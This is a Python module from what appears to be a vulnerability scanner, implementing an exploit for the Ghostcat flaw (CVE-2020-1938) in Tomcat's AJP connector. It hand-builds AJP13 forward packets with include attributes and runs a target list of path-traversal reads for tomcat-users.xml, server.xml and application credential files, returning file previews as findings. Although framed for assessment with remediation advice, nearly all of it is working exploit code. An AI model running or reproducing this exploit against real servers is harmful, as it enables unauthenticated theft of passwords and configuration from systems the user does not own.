"""
Ghostcat (CVE-2020-1938) File Explorer
─────────────────────────────────────────────
Leverages the AJP vulnerability to read sensitive files from the 
Tomcat installation without authentication.
"""

import socket
import struct
from typing import List, Optional

from .base import BaseScannerModule, Finding
from config import (
    RISK_CRITICAL,
    RISK_HIGH,
    RISK_MEDIUM,
    RISK_INFO,
    SOCKET_TIMEOUT,
)

# Sensitive files to probe via Ghostcat
# Paths are relative to the webapp root or use traversal to reach conf/
GHOSTCAT_TARGETS = [
    # ── Root / Default App ────────────────────────────────────────────────
    "/WEB-INF/web.xml",
    "/WEB-INF/tomcat-users.xml",
    "WEB-INF/web.xml",
    "WEB-INF/tomcat-users.xml",
    
    # ── Traversal to conf/ ───────────────────────────────────────────────
    "/WEB-INF/../../conf/tomcat-users.xml",
    "/WEB-INF/../../../conf/tomcat-users.xml",
    "/WEB-INF/../../conf/server.xml",
    "/WEB-INF/../../../conf/server.xml",
    "/WEB-INF/../../conf/context.xml",
    "/WEB-INF/../../../conf/context.xml",
    "/WEB-INF/../../conf/logging.properties",
    
    # ── Application Source/Classes ─────────────────────────────────────────
    "/WEB-INF/classes/application.properties",
    "/WEB-INF/classes/application.yml",
    "/WEB-INF/classes/database.properties",
    "/WEB-INF/classes/hibernate.cfg.xml",
    
    # ── Special Tomcat Paths ───────────────────────────────────────────────
    "/manager/WEB-INF/web.xml",
    "/host-manager/WEB-INF/web.xml",
    "/docs/WEB-INF/web.xml",
    "/examples/WEB-INF/web.xml",
    "manager/WEB-INF/web.xml",
    "examples/WEB-INF/web.xml",
]

class GhostcatExplorer(BaseScannerModule):
    """
    Automated explorer for Ghostcat (CVE-2020-1938) vulnerability.
    Probes for sensitive files using the AJP protocol.
    """
    
    name = "Ghostcat Explorer"
    description = (
        "Leverages AJP (port 8009) to probe for sensitive files (web.xml, "
        "tomcat-users.xml, server.xml) without authentication."
    )

    def run(self) -> List[Finding]:
        ajp_port = 8009
        host = self.target
        
        # Check if AJP port is open first
        if not self._is_port_open(host, ajp_port):
            return self.findings

        print(f"    [*] AJP Port 8009 is OPEN. Starting file exploration...")
        
        found_count = 0
        for target_file in GHOSTCAT_TARGETS:
            try:
                content = self._read_ajp_file(host, ajp_port, target_file)
                if content and len(content) > 50:
                    found_count += 1
                    risk = RISK_CRITICAL if "tomcat-users" in target_file or "password" in content.lower() else RISK_HIGH
                    
                    self.add_finding(
                        title=f"Ghostcat: Successful Read of {target_file}",
                        risk_level=risk,
                        description=f"Successfully extracted {len(content)} bytes from {target_file} via Ghostcat.",
                        detail=(
                            f"File Path: {target_file}\n"
                            f"Content Length: {len(content)} bytes\n"
                            f"Preview:\n{content[:500]}..."
                        ),
                        recommendation="Disable AJP or secure it with a secret. Upgrade Tomcat.",
                        evidence={"path": target_file, "content_preview": content[:1000]}
                    )
                    print(f"      [+] Found: {target_file} ({len(content)} bytes)")
            except Exception:
                continue
                
        if found_count == 0:
            self.add_finding(
                title="Ghostcat: AJP port open but no files read",
                risk_level=RISK_MEDIUM,
                description="AJP port is open, but common sensitive paths could not be read. Secret might be required.",
                recommendation="Still recommend disabling AJP if not used.",
            )
            
        return self.findings

    def _is_port_open(self, host: str, port: int) -> bool:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(SOCKET_TIMEOUT)
            result = sock.connect_ex((host, port))
            sock.close()
            return result == 0
        except Exception:
            return False

    def _read_ajp_file(self, host: str, port: int, target_file: str) -> Optional[str]:
        """Performs the AJP FORWARD request to read a file."""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(SOCKET_TIMEOUT)
        
        try:
            sock.connect((host, port))
            
            # AJP13 Forward Request
            method = 2  # GET
            protocol = "HTTP/1.1"
            req_uri = "/"
            remote_addr = "127.0.0.1"
            remote_host = "127.0.0.1"
            server_name = host
            server_port = 80
            
            # Attributes for File Inclusion
            attributes = b""
            # javax.servlet.include.request_uri
            attributes += b"\x0E" + self._ajp_string("javax.servlet.include.request_uri") + self._ajp_string(target_file)
            # javax.servlet.include.servlet_path
            attributes += b"\x0E" + self._ajp_string("javax.servlet.include.servlet_path") + self._ajp_string(target_file)
            attributes += b"\xFF" # End
            
            # Data portion
            data = b"\x02" # FORWARD
            data += struct.pack(">B", method)
            data += self._ajp_string(protocol)
            data += self._ajp_string(req_uri)
            data += self._ajp_string(remote_addr)
            data += self._ajp_string(remote_host)
            data += self._ajp_string(server_name)
            data += struct.pack(">H", server_port)
            data += b"\x00" # is_ssl
            data += struct.pack(">H", 1) # Header count (Host only)
            data += b"\xA0\x0B" + self._ajp_string(server_name) # Host header
            data += attributes
            
            # Packet preamble
            packet = b"\x12\x34" + struct.pack(">H", len(data)) + data
            sock.send(packet)
            
            # Collect response (Body chunks)
            response_text = ""
            while True:
                header = sock.recv(4)
                if not header or len(header) < 4: break
                
                magic, length = struct.unpack(">HH", header)
                if magic != 0x4142: break # 'AB' magic for server->client
                
                body = sock.recv(length)
                if not body: break
                
                prefix = body[0]
                if prefix == 0x03: # SEND_BODY_CHUNK
                    chunk_len = struct.unpack(">H", body[1:3])[0]
                    if chunk_len > 0:
                        response_text += body[3:3+chunk_len].decode('utf-8', errors='replace')
                elif prefix == 0x05: # END_RESPONSE
                    break
                    
            return response_text if response_text else None
            
        except Exception:
            return None
        finally:
            sock.close()

    def _ajp_string(self, s: str) -> bytes:
        encoded = s.encode("utf-8")
        return struct.pack(">H", len(encoded)) + encoded + b"\x00"
